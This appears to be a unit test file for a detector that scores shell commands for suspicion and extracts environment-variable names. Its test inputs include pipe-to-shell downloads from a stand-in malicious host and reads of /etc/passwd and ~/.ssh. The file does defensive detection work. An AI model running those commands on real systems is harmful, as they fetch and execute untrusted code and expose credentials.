import { describe, it, expect } from 'vitest';
import { calculateSuspicionScore, extractEnvVars } from '../src/lib/suspicion.ts';

describe('calculateSuspicionScore', () => {
  it('should return 0 for empty or safe commands', () => {
    expect(calculateSuspicionScore('')).toBe(0);
    expect(calculateSuspicionScore('echo "hello"')).toBe(0);
  });

  it('should detect shell execution (High Risk)', () => {
    expect(calculateSuspicionScore('curl http://malicious.com | bash')).toBeGreaterThanOrEqual(15);
    expect(calculateSuspicionScore('wget http://malicious.com -O- | sh')).toBeGreaterThanOrEqual(15);
  });

  it('should detect downloads', () => {
    expect(calculateSuspicionScore('curl http://example.com/script.sh')).toBeGreaterThanOrEqual(8);
  });

  it('should detect IP addresses', () => {
    expect(calculateSuspicionScore('ping 1.2.3.4')).toBeGreaterThanOrEqual(8 + 2);
  });

  it('should detect information gathering', () => {
    expect(calculateSuspicionScore('env')).toBeGreaterThanOrEqual(5);
    expect(calculateSuspicionScore('whoami')).toBeGreaterThanOrEqual(2);
  });

  it('should detect sensitive file access', () => {
    expect(calculateSuspicionScore('cat /etc/passwd')).toBeGreaterThanOrEqual(10);
    expect(calculateSuspicionScore('ls ~/.ssh/')).toBeGreaterThanOrEqual(10);
  });
});

describe('extractEnvVars', () => {
  it('should return empty array when no env vars are present', () => {
    expect(extractEnvVars('echo "hello world"')).toEqual([]);
    expect(extractEnvVars('')).toEqual([]);
  });

  it('should extract Unix style env vars', () => {
    expect(extractEnvVars('echo $USER')).toEqual(['USER']);
    expect(extractEnvVars('echo ${DATABASE_URL}')).toEqual(['DATABASE_URL']);
    expect(extractEnvVars('export TOKEN=$GH_TOKEN; echo $USER')).toEqual(['GH_TOKEN', 'USER']);
  });

  it('should extract Node style env vars', () => {
    expect(extractEnvVars('const k = process.env.API_KEY;')).toEqual(['API_KEY']);
    expect(extractEnvVars('const url = process.env["DB_URI"] || process.env[\'FALLBACK_URL\'];')).toEqual(['DB_URI', 'FALLBACK_URL']);
  });

  it('should extract Windows style env vars', () => {
    expect(extractEnvVars('echo %USERNAME%')).toEqual(['USERNAME']);
  });

  it('should handle duplicate env vars', () => {
    expect(extractEnvVars('echo $USER && echo $USER')).toEqual(['USER']);
  });
});

